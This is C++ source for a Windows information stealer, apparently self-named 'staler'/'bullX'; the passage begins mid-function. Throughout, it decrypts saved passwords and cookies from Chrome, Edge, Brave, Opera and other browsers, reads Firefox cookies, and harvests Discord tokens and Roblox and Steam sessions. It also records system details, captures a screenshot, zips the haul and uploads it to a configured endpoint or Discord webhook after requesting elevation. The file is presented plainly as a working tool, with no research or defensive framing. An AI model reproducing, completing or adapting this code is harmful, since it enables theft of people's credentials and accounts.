            }
        }
        if (!token_char((unsigned char)s[i]) && s[i] != '.') {
            ++i;
            continue;
        }
        size_t j = i;
        while (j < n && (token_char((unsigned char)s[j]) || s[j] == '.')) ++j;
        if (j - i <= 160) {
            const std::string run = s.substr(i, j - i);
            const size_t d1 = run.find('.');
            if (d1 != std::string::npos) {
                const size_t d2 = run.find('.', d1 + 1);
                if (d2 != std::string::npos && run.find('.', d2 + 1) == std::string::npos) {
                    const std::string a = run.substr(0, d1);
                    const std::string b = run.substr(d1 + 1, d2 - d1 - 1);
                    const std::string c = run.substr(d2 + 1);
                    bool ok = a.size() >= 20 && a.size() <= 28 && b.size() >= 5 && b.size() <= 10 &&
                              c.size() >= 27 && c.size() <= 80;
                    if (ok) {
                        std::string ta = a;
                        for (char& ch : ta) {
                            if (ch == '-') ch = '+';
                            else if (ch == '_') ch = '/';
                        }
                        const auto id = b64_decode(ta);
                        ok = id.size() >= 15 && id.size() <= 22;
                        for (uint8_t x : id) if (x < '0' || x > '9') { ok = false; break; }
                    }
                    if (ok) found.push_back(run);
                }
            }
        }
        i = (j > i) ? j : i + 1;
    }
}

void emit_tokens(const std::string& text, const std::string& browser,
                 const std::string& profile, const std::string& source) {
    std::vector<std::string> found;
    extract_tokens(text, found);
    for (const std::string& tok : found) {
        if (!g_tokens_seen.insert(tok).second) continue;
        g_tokens += one_line(browser) + "\t" + one_line(profile) + "\t" + one_line(source) + "\t" +
                    one_line(tok) + "\n";
    }
}

void scan_decrypted_blob(const std::vector<uint8_t>& blob, const OscryptKey& key,
                         const std::string& browser, const std::string& profile,
                         const std::string& source) {
    if (blob.empty() || blob.size() > (2u << 20)) return;
    auto plain = oscrypt_decrypt(blob, key);
    if (!plain) return;
    emit_tokens(std::string(plain->begin(), plain->end()), browser, profile, source);
}

void scan_token_value(const std::vector<uint8_t>& val, const OscryptKey& key,
                      const std::string& browser, const std::string& profile,
                      const std::string& source) {
    const std::string text = dom_value_string(val);
    emit_tokens(text, browser, profile, source);

    static const char kPrefix[] = "dQw4w9WgXcQ:";
    if (text.rfind(kPrefix, 0) == 0) {
        std::string b64 = text.substr(sizeof(kPrefix) - 1);
        for (char& c : b64) {
            if (c == '-') c = '+';
            else if (c == '_') c = '/';
        }
        auto blob = b64_decode(b64);
        if (!blob.empty()) scan_decrypted_blob(blob, key, browser, profile, source);
    }
    if (text.rfind("v10", 0) == 0 || text.rfind("v11", 0) == 0) {
        scan_decrypted_blob(std::vector<uint8_t>(text.begin(), text.end()), key, browser, profile,
                            source);
    }
    if (val.size() >= 16 && val[0] == 1 && val[1] == 0 && val[2] == 0 && val[3] == 0) {
        scan_decrypted_blob(val, key, browser, profile, source);
    }
}

void consider_leveldb_record(const std::string& raw_key, const std::string& raw_val,
                             const OscryptKey& key, const std::string& browser,
                             const std::string& profile, const std::string& source) {
    if (raw_val.empty() || raw_val.size() > (1u << 20)) return;
    std::string kl = raw_key;
    for (char& c : kl) c = (char)std::tolower((unsigned char)c);
    bool hit = kl.find("token") != std::string::npos || kl.find("discord") != std::string::npos;
    if (!hit) hit = raw_val.find("dQw4w9WgXcQ") != std::string::npos;
    if (!hit) return;
    std::vector<uint8_t> val(raw_val.begin(), raw_val.end());
    scan_token_value(val, key, browser, profile, source);
}

void scan_leveldb_dir(const fs::path& dir, const OscryptKey& key, const std::string& browser,
                      const std::string& profile) {
    std::error_code ec;
    if (!fs::exists(dir, ec) || !fs::is_directory(dir, ec)) return;
    int files = 0;
    size_t total = 0;
    for (fs::directory_iterator it(dir, ec), end; it != end && files < 96; it.increment(ec)) {
        if (ec) break;
        std::error_code dec;
        if (!it->is_regular_file(dec)) continue;
        const std::wstring ext = it->path().extension().wstring();
        if (ext != L".log" && ext != L".ldb" && ext != L".sst") continue;
        auto raw = read_file(it->path().wstring());
        if (!raw || raw->empty() || raw->size() > (32u << 20)) continue;
        total += raw->size();
        if (total > (128u << 20)) break;
        ++files;
        const std::string source = utf8(it->path().filename().wstring());
        auto cb = [&](const std::string& k, const std::string& v) {
            consider_leveldb_record(k, v, key, browser, profile, source);
        };
        if (ext == L".log") walk_log(*raw, cb);
        else walk_sstable(*raw, cb);
        if (raw->size() <= (4u << 20))
            emit_tokens(std::string(raw->begin(), raw->end()), browser, profile,
                        source + " (raw)");
    }
}

// ---------------------------------------------------------------- sqlite

std::string col_text(sqlite3_stmt* st, int i) {
    const unsigned char* t = sqlite3_column_text(st, i);
    int n = sqlite3_column_bytes(st, i);
    return (t && n > 0) ? std::string((const char*)t, (size_t)n) : std::string();
}

sqlite3* open_copy(const fs::path& src, const fs::path& dst) {
    std::error_code ec;
    fs::remove(dst, ec);
    {
        fs::path w = dst;
        w += L"-wal";
        fs::remove(w, ec);
    }
    if (!copy_shared_file(src.wstring(), dst.wstring())) return nullptr;
    {
        fs::path sw = src;
        sw += L"-wal";
        fs::path dw = dst;
        dw += L"-wal";
        copy_shared_file(sw.wstring(), dw.wstring()); // absent WAL is normal
    }
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(utf8(dst.wstring()).c_str(), &db, SQLITE_OPEN_READWRITE, nullptr) != SQLITE_OK) {
        if (db) sqlite3_close(db);
        return nullptr;
    }
    return db;
}

void collect_cookies(sqlite3* db, const OscryptKey& key, const std::string& browser,
                     const std::string& profile) {
    int dbver = 0;
    {
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, "SELECT value FROM meta WHERE key='version'", -1, &st, nullptr) == SQLITE_OK) {
            if (sqlite3_step(st) == SQLITE_ROW) {
                std::string v = col_text(st, 0);
                if (!v.empty()) dbver = std::atoi(v.c_str());
            }
            sqlite3_finalize(st);
        }
    }

    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT host_key,name,value,encrypted_value,path FROM cookies",
            -1, &st, nullptr) != SQLITE_OK) return;

    while (sqlite3_step(st) == SQLITE_ROW) {
        std::string host = col_text(st, 0);
        std::string name = col_text(st, 1);
        std::string plain = col_text(st, 2);
        std::string path = col_text(st, 4);

        if (plain.empty()) {
            const void* blob = sqlite3_column_blob(st, 3);
            int n = sqlite3_column_bytes(st, 3);
            if (!blob || n <= 0) continue;
            std::vector<uint8_t> b((const uint8_t*)blob, (const uint8_t*)blob + n);
            const bool is_v20 = b.size() >= 3 && std::memcmp(b.data(), "v20", 3) == 0;
            auto dec = oscrypt_decrypt(b, key);
            if (!dec) continue;
            if ((dbver >= 24 || is_v20) && dec->size() >= 32)
                dec->erase(dec->begin(), dec->begin() + 32);
            plain.assign(dec->begin(), dec->end());
        }
        if (name.empty()) continue;
        add_cookie(browser, profile, host, name, plain, path);
    }
    sqlite3_finalize(st);
}

void collect_logins(sqlite3* db, const OscryptKey& key, const std::string& browser,
                    const std::string& profile) {
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db,
            "SELECT origin_url,username_value,password_value FROM logins",
            -1, &st, nullptr) != SQLITE_OK) return;

    while (sqlite3_step(st) == SQLITE_ROW) {
        std::string origin = col_text(st, 0);
        std::string user = col_text(st, 1);
        const void* blob = sqlite3_column_blob(st, 2);
        int n = sqlite3_column_bytes(st, 2);
        if (!blob || n <= 0) continue;
        std::vector<uint8_t> b((const uint8_t*)blob, (const uint8_t*)blob + n);
        auto dec = oscrypt_decrypt(b, key);
        if (!dec) continue;
        std::string pass(dec->begin(), dec->end());
        if (user.empty() && pass.empty()) continue;
        add_login(browser, profile, origin, user, pass);
    }
    sqlite3_finalize(st);
}

void dump_profile(const wchar_t* browser_w, const std::wstring& profile_w, const fs::path& pdir,
                  const OscryptKey& key, const fs::path& tmp, uint16_t flags) {
    const std::string browser = utf8(browser_w);
    const std::string profile = utf8(profile_w);
    std::error_code ec;

    if (flags & 1u) {
        const fs::path cookie_candidates[] = {pdir / L"Network" / L"Cookies", pdir / L"Cookies"};
        for (const fs::path& src : cookie_candidates) {
            if (!fs::exists(src, ec)) continue;
            if (sqlite3* db = open_copy(src, tmp / L"cookies.db")) {
                collect_cookies(db, key, browser, profile);
                sqlite3_close(db);
            }
            break;
        }
    }
    if (flags & 2u) {
        const wchar_t* login_files[] = {L"Login Data", L"Login Data For Account"};
        for (const wchar_t* lf : login_files) {
            if (!fs::exists(pdir / lf, ec)) continue;
            if (sqlite3* db = open_copy(pdir / lf, tmp / L"logins.db")) {
                collect_logins(db, key, browser, profile);
                sqlite3_close(db);
            }
        }
    }
    if (flags & 8u)
        scan_leveldb_dir(pdir / L"Local Storage" / L"leveldb", key, browser, profile);
}

// Firefox keeps moz_cookies.value in plaintext. Profile folders are named
// "<8-char salt>.<profile name>"; strip the salt for the output filename.
std::string firefox_profile_label(const std::wstring& dirname) {
    std::string n = utf8(dirname);
    if (n.size() > 9 && n[8] == '.') {
        bool salt = true;
        for (size_t i = 0; i < 8; ++i) {
            if (!std::isalnum((unsigned char)n[i])) { salt = false; break; }
        }
        if (salt) return n.substr(9);
    }
    return n;
}

void collect_firefox(const fs::path& root, const fs::path& tmp) {
    std::error_code ec;
    const fs::path profiles_dir = root / L"Profiles";
    if (!fs::exists(profiles_dir, ec)) return;
    int idx = 0;
    for (fs::directory_iterator it(profiles_dir, ec), end; it != end; it.increment(ec)) {
        if (ec) break;
        std::error_code dec;
        if (!it->is_directory(dec)) continue;
        const fs::path src = it->path() / L"cookies.sqlite";
        if (!fs::exists(src, dec)) continue;
        const fs::path dst = tmp / (L"ff_cookies_" + std::to_wstring(++idx) + L".db");
        sqlite3* db = open_copy(src, dst);
        if (!db) continue;
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, "SELECT host,name,value,path FROM moz_cookies",
                               -1, &st, nullptr) == SQLITE_OK) {
            const std::string profile = firefox_profile_label(it->path().filename().wstring());
            while (sqlite3_step(st) == SQLITE_ROW) {
                std::string host = col_text(st, 0);
                std::string name = col_text(st, 1);
                std::string value = col_text(st, 2);
                std::string path = col_text(st, 3);
                if (name.empty()) continue;
                add_cookie("firefox", profile, host, name, value, path);
            }
            sqlite3_finalize(st);
        }
        sqlite3_close(db);
    }
}

// ---------------------------------------------------------------- pcinfo

std::string build_pcinfo() {
    wchar_t comp[256]{}, user[256]{};
    DWORD cn = 256, un = 256;
    if (!GetComputerNameW(comp, &cn)) comp[0] = 0;
    if (!GetUserNameW(user, &un)) user[0] = 0;

    const std::wstring prod = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"ProductName");
    const std::wstring disp = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"DisplayVersion");
    const std::wstring build_s = reg_str(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"CurrentBuildNumber");
    const DWORD ubr = reg_dword(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"UBR", 0);
    const std::wstring cpu = reg_str(HKEY_LOCAL_MACHINE,
        L"HARDWARE\\DESCRIPTION\\System\\CentralProcessor\\0", L"ProcessorNameString");
    const std::wstring gpu = reg_str(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000",
        L"DriverDesc");

    SYSTEM_INFO si{};
    GetNativeSystemInfo(&si);
    const wchar_t* arch = L"x64";
    if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_ARM64) arch = L"arm64";
    else if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL) arch = L"x86";

    MEMORYSTATUSEX ms{};
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    const double ram_gb = (double)ms.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);

    SYSTEMTIME lt{};
    GetLocalTime(&lt);

    wchar_t line[1024]{};
    std::string s;
    auto add = [&](const wchar_t* k, const std::wstring& v) {
        s += utf8(k) + ": " + utf8(v) + "\n";
    };
    add(L"hostname", comp);
    add(L"username", user);
    add(L"os", prod.empty() ? L"Windows" : prod);
    swprintf(line, 1024, L"%ls.%lu", build_s.empty() ? L"0" : build_s.c_str(), (unsigned long)ubr);
    add(L"build", line);
    if (!disp.empty()) add(L"version", disp);
    add(L"arch", arch);
    add(L"cpu", cpu);
    swprintf(line, 1024, L"%u", (unsigned)si.dwNumberOfProcessors);
    add(L"cores", line);
    swprintf(line, 1024, L"%.1f GB", ram_gb);
    add(L"ram", line);
    if (!gpu.empty()) add(L"gpu", gpu);
    swprintf(line, 1024, L"%d x %d", (int)GetSystemMetrics(SM_CXVIRTUALSCREEN),
             (int)GetSystemMetrics(SM_CYVIRTUALSCREEN));
    add(L"screen", line);
    swprintf(line, 1024, L"%04u-%02u-%02u %02u:%02u:%02u", lt.wYear, lt.wMonth, lt.wDay,
             lt.wHour, lt.wMinute, lt.wSecond);
    add(L"local_time", line);
    return s;
}

// ---------------------------------------------------------------- screenshot + zip

// Full virtual desktop via GDI BitBlt, encoded as PNG through GDI+.
std::vector<uint8_t> capture_screenshot(const fs::path& tmp) {
    const int vx = GetSystemMetrics(SM_XVIRTUALSCREEN);
    const int vy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int vw = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int vh = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (vw <= 0 || vh <= 0) {
        vw = GetSystemMetrics(SM_CXSCREEN);
        vh = GetSystemMetrics(SM_CYSCREEN);
    }
    if (vw <= 0 || vh <= 0 || vw > 16384 || vh > 16384) return {};

    HDC screen = GetDC(nullptr);
    if (!screen) return {};
    HDC mem = CreateCompatibleDC(screen);
    if (!mem) {
        ReleaseDC(nullptr, screen);
        return {};
    }
    HBITMAP bmp = CreateCompatibleBitmap(screen, vw, vh);
    if (!bmp) {
        DeleteDC(mem);
        ReleaseDC(nullptr, screen);
        return {};
    }
    HGDIOBJ old = SelectObject(mem, bmp);
    const BOOL blt = BitBlt(mem, 0, 0, vw, vh, screen, vx, vy, SRCCOPY | CAPTUREBLT);
    SelectObject(mem, old);
    ReleaseDC(nullptr, screen);
    DeleteDC(mem);
    if (!blt) {
        DeleteObject(bmp);
        return {};
    }

    std::vector<uint8_t> out;
    CLSID png_clsid{};
    UINT num = 0, size = 0;
    if (Gdiplus::GetImageEncodersSize(&num, &size) == Gdiplus::Ok && size > 0) {
        std::vector<uint8_t> buf(size);
        auto* enc = reinterpret_cast<Gdiplus::ImageCodecInfo*>(buf.data());
        if (Gdiplus::GetImageEncoders(num, size, enc) == Gdiplus::Ok) {
            for (UINT i = 0; i < num; ++i) {
                if (enc[i].MimeType && std::wcscmp(enc[i].MimeType, L"image/png") == 0) {
                    png_clsid = enc[i].Clsid;
                    break;
                }
            }
        }
    }
    if (png_clsid.Data1 != 0) {
        fs::path shot = tmp / L"shot.png";
        {
            Gdiplus::Bitmap gbmp(bmp, nullptr);
            if (gbmp.GetLastStatus() == Gdiplus::Ok &&
                gbmp.Save(shot.c_str(), &png_clsid, nullptr) == Gdiplus::Ok) {
                if (auto raw = read_file(shot.wstring())) out = std::move(*raw);
            }
        }
        std::error_code ec;
        fs::remove(shot, ec);
    }
    DeleteObject(bmp);
    return out;
}

uint32_t crc32_bytes(const uint8_t* d, size_t n) {
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; ++i) {
        crc ^= d[i];
        for (int k = 0; k < 8; ++k)
            crc = (crc >> 1) ^ ((crc & 1u) ? 0xEDB88320u : 0u);
    }
    return crc ^ 0xFFFFFFFFu;
}

void zip16(std::vector<uint8_t>& v, uint16_t x) {
    v.push_back((uint8_t)(x & 0xFF));
    v.push_back((uint8_t)(x >> 8));
}

void zip32(std::vector<uint8_t>& v, uint32_t x) {
    for (int i = 0; i < 4; ++i) v.push_back((uint8_t)((x >> (8 * i)) & 0xFF));
}

struct ZipDirEntry {
    std::string name;
    uint32_t crc;
    uint32_t size;
    uint32_t offset;
};

std::vector<uint8_t> make_zip(const std::vector<std::pair<std::string, std::vector<uint8_t>>>& entries) {
    std::vector<uint8_t> out;
    std::vector<ZipDirEntry> dir;
    const uint16_t kTime = 0x6000;
    const uint16_t kDate = 0x5D99;
    for (const auto& e : entries) {
        if (e.first.empty() || e.first.size() > 255 || e.second.size() > 0x7FFFFFFFu) continue;
        const uint32_t sz = (uint32_t)e.second.size();
        const uint32_t crc = crc32_bytes(e.second.data(), e.second.size());
        const uint32_t off = (uint32_t)out.size();
        zip32(out, 0x04034b50u);
        zip16(out, 20); zip16(out, 0); zip16(out, 0);
        zip16(out, kTime); zip16(out, kDate);
        zip32(out, crc); zip32(out, sz); zip32(out, sz);
        zip16(out, (uint16_t)e.first.size()); zip16(out, 0);
        out.insert(out.end(), e.first.begin(), e.first.end());
        out.insert(out.end(), e.second.begin(), e.second.end());
        dir.push_back({e.first, crc, sz, off});
    }
    const uint32_t cd_off = (uint32_t)out.size();
    for (const auto& d : dir) {
        zip32(out, 0x02014b50u);
        zip16(out, 20); zip16(out, 20); zip16(out, 0); zip16(out, 0);
        zip16(out, kTime); zip16(out, kDate);
        zip32(out, d.crc); zip32(out, d.size); zip32(out, d.size);
        zip16(out, (uint16_t)d.name.size());
        zip16(out, 0); zip16(out, 0); zip16(out, 0); zip16(out, 0);
        zip32(out, 0); zip32(out, d.offset);
        out.insert(out.end(), d.name.begin(), d.name.end());
    }
    const uint32_t cd_size = (uint32_t)out.size() - cd_off;
    zip32(out, 0x06054b50u);
    zip16(out, 0); zip16(out, 0);
    zip16(out, (uint16_t)dir.size()); zip16(out, (uint16_t)dir.size());
    zip32(out, cd_size); zip32(out, cd_off); zip16(out, 0);
    return out;
}

// ---------------------------------------------------------------- transport

bool http_post(const wchar_t* url, const std::vector<uint8_t>& body) {
    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{}, extra[1024]{};
    uc.lpszHostName = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = 1024;
    uc.lpszExtraInfo = extra;
    uc.dwExtraInfoLength = 1024;
    if (!WinHttpCrackUrl(url, 0, 0, &uc)) return false;

    std::wstring target = path;
    target += extra;

    std::wstring host_l = host;
    for (auto& ch : host_l) ch = (wchar_t)std::towlower(ch);
    std::wstring target_l = target;
    for (auto& ch : target_l) ch = (wchar_t)std::towlower(ch);
    const bool is_discord = host_l.find(L"discord") != std::wstring::npos ||
                            target_l.find(L"/api/webhooks/") != std::wstring::npos;

    std::wstring headers = L"Content-Type: application/zip\r\n";
    std::vector<uint8_t> multipart;
    const std::vector<uint8_t>* payload = &body;

    if (is_discord) {
        uint8_t rnd[8]{};
        BCryptGenRandom(nullptr, rnd, (ULONG)sizeof rnd, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
        std::string boundary = "----bullX";
        static const char kHex[] = "0123456789abcdef";
        for (uint8_t b : rnd) {
            boundary += kHex[b >> 4];
            boundary += kHex[b & 0xF];
        }
        auto append = [&](const std::string& s) {
            multipart.insert(multipart.end(), s.begin(), s.end());
        };
        append("--" + boundary +
               "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
               "Content-Type: application/json\r\n\r\n");
        append("{\"content\":\"bullX bundle\",\"attachments\":[{\"id\":0,\"filename\":\"bundle.zip\"}]}");
        append("\r\n--" + boundary +
               "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\"bundle.zip\"\r\n"
               "Content-Type: application/zip\r\n\r\n");
        multipart.insert(multipart.end(), body.begin(), body.end());
        append("\r\n--" + boundary + "--\r\n");

        headers = L"Content-Type: multipart/form-data; boundary=";
        for (char ch : boundary) headers += (wchar_t)(unsigned char)ch;
        headers += L"\r\n";
        payload = &multipart;
    }

    HINTERNET h = WinHttpOpen(L"staler/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!h) return false;

    bool ok = false;
    HINTERNET c = WinHttpConnect(h, host, uc.nPort, 0);
    if (c) {
        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET r = WinHttpOpenRequest(c, L"POST", target.c_str(), nullptr,
                                         WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (r) {
            BOOL sent = WinHttpSendRequest(r, headers.c_str(), (DWORD)-1,
                                           (LPVOID)(payload->empty() ? nullptr : payload->data()),
                                           (DWORD)payload->size(), (DWORD)payload->size(), 0);
            if (sent && WinHttpReceiveResponse(r, nullptr)) {
                DWORD status = 0, len = sizeof(status);
                if (WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        nullptr, &status, &len, nullptr)) {
                    ok = (status >= 200 && status < 300);
                }
            }
            WinHttpCloseHandle(r);
        }
        WinHttpCloseHandle(c);
    }
    WinHttpCloseHandle(h);
    return ok;
}

struct Root {
    const wchar_t* name;
    fs::path path;
};

std::vector<Root> browser_roots(uint16_t flags) {
    std::vector<Root> v;
    const std::wstring local = env_var(L"LOCALAPPDATA");
    const std::wstring roaming = env_var(L"APPDATA");
    if (!local.empty()) {
        const fs::path l(local);
        if (flags & (1u << 8))  v.push_back({L"chrome",   l / L"Google" / L"Chrome" / L"User Data"});
        if (flags & (1u << 9))  v.push_back({L"edge",     l / L"Microsoft" / L"Edge" / L"User Data"});
        if (flags & (1u << 10)) v.push_back({L"brave",    l / L"BraveSoftware" / L"Brave-Browser" / L"User Data"});
        if (flags & (1u << 11)) v.push_back({L"vivaldi",  l / L"Vivaldi" / L"User Data"});
        if (flags & (1u << 12)) v.push_back({L"chromium", l / L"Chromium" / L"User Data"});
    }
    if (!roaming.empty() && (flags & (1u << 13))) {
        v.push_back({L"opera", fs::path(roaming) / L"Opera Software" / L"Opera Stable"});
    }
    return v;
}

struct DiscordRoot {
    const wchar_t* name;
    fs::path path;
};

std::vector<DiscordRoot> discord_roots() {
    std::vector<DiscordRoot> v;
    const std::wstring roaming = env_var(L"APPDATA");
    const std::wstring local = env_var(L"LOCALAPPDATA");
    if (!roaming.empty()) {
        const fs::path r(roaming);
        v.push_back({L"discord",            r / L"discord"});
        v.push_back({L"discordcanary",      r / L"discordcanary"});
        v.push_back({L"discordptb",         r / L"discordptb"});
        v.push_back({L"discorddevelopment", r / L"discorddevelopment"});
        v.push_back({L"Lightcord",          r / L"Lightcord"});
    }
    if (!local.empty()) {
        const fs::path l(local);
        v.push_back({L"Discord",       l / L"Discord"});
        v.push_back({L"DiscordCanary", l / L"DiscordCanary"});
        v.push_back({L"DiscordPTB",    l / L"DiscordPTB"});
    }
    return v;
}

} // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    // v20 app-bound keys live behind the SYSTEM elevation store; relaunch raised.
    if (!IsUserAnAdmin()) {
        wchar_t self[MAX_PATH]{};
        if (GetModuleFileNameW(nullptr, self, MAX_PATH)) {
            HINSTANCE h = ShellExecuteW(nullptr, L"runas", self, nullptr, nullptr, SW_SHOWNORMAL);
            if ((INT_PTR)h > 32) return 0;
        }
    }
    std::error_code ec;
    const Config conf = load_config();
    fs::path tmp = fs::temp_directory_path(ec) / (L"stl_" + std::to_wstring(GetCurrentProcessId()));
    fs::create_directories(tmp, ec);

    SetProcessDPIAware();
    Gdiplus::GdiplusStartupInput gsi;
    ULONG_PTR gdip_token = 0;
    const bool gdip_ok = (Gdiplus::GdiplusStartup(&gdip_token, &gsi, nullptr) == Gdiplus::Ok);

    g_cookie_files.clear();
    g_login_roblox = kCookieHeader;
    g_login_steam = kCookieHeader;
    g_passwords = "# browser\tprofile\torigin\tusername\tpassword\n";
    g_tokens = "# browser\tprofile\tsource\ttoken\n";
    g_tokens_seen.clear();

    try {
        for (const Root& r : browser_roots(conf.flags)) {
            if (!fs::exists(r.path, ec)) continue;
            OscryptKey key = load_oscrypt_key(r.path / L"Local State");

            std::vector<std::pair<std::wstring, fs::path>> profiles;
            for (fs::directory_iterator it(r.path, ec), end; it != end; it.increment(ec)) {
                if (ec) break;
                std::error_code dec;
                if (!it->is_directory(dec)) continue;
                std::wstring n = it->path().filename().wstring();
                if (n == L"Default" || n.rfind(L"Profile ", 0) == 0) profiles.emplace_back(n, it->path());
            }
            if (profiles.empty()) profiles.emplace_back(L"Default", r.path); // Opera layout
            for (const auto& pr : profiles)
                dump_profile(r.name, pr.first, pr.second, key, tmp, conf.flags);
        }
        if (conf.flags & 1u) {
            const std::wstring roaming = env_var(L"APPDATA");
            if (!roaming.empty())
                collect_firefox(fs::path(roaming) / L"Mozilla" / L"Firefox", tmp);
        }
        if (conf.flags & 8u) {
            for (const DiscordRoot& dr : discord_roots()) {
                if (!fs::exists(dr.path, ec)) continue;
                OscryptKey key = load_oscrypt_key(dr.path / L"Local State");
                scan_leveldb_dir(dr.path / L"Local Storage" / L"leveldb", key, "discord",
                                 utf8(dr.name));
            }
        }
    } catch (...) {
    }

    std::vector<uint8_t> selfie;
    if (gdip_ok) {
        selfie = capture_screenshot(tmp);
        Gdiplus::GdiplusShutdown(gdip_token);
    }
    fs::remove_all(tmp, ec);

    const std::string pcinfo = build_pcinfo();
    std::vector<std::pair<std::string, std::vector<uint8_t>>> entries;
    entries.emplace_back("login/roblox.txt", std::vector<uint8_t>(g_login_roblox.begin(), g_login_roblox.end()));
    entries.emplace_back("login/steam.txt", std::vector<uint8_t>(g_login_steam.begin(), g_login_steam.end()));
    for (const auto& f : g_cookie_files)
        entries.emplace_back(f.first, std::vector<uint8_t>(f.second.begin(), f.second.end()));
    entries.emplace_back("passwords.txt", std::vector<uint8_t>(g_passwords.begin(), g_passwords.end()));
    entries.emplace_back("discord_tokens.txt", std::vector<uint8_t>(g_tokens.begin(), g_tokens.end()));
    entries.emplace_back("pcinfo.txt", std::vector<uint8_t>(pcinfo.begin(), pcinfo.end()));
    if (!selfie.empty()) entries.emplace_back("selfie.png", std::move(selfie));
    const std::vector<uint8_t> archive = make_zip(entries);

    bool delivered = false;
    if (!conf.endpoint.empty()) delivered = http_post(conf.endpoint.c_str(), archive);
    if (!delivered) {
        wchar_t exe[MAX_PATH]{};
        DWORD n = GetModuleFileNameW(nullptr, exe, MAX_PATH);
        fs::path dir = (n > 0) ? fs::path(exe).parent_path() : fs::current_path(ec);
        write_file(dir / cfg::kArchiveName, archive);
    }
    return 0;
}
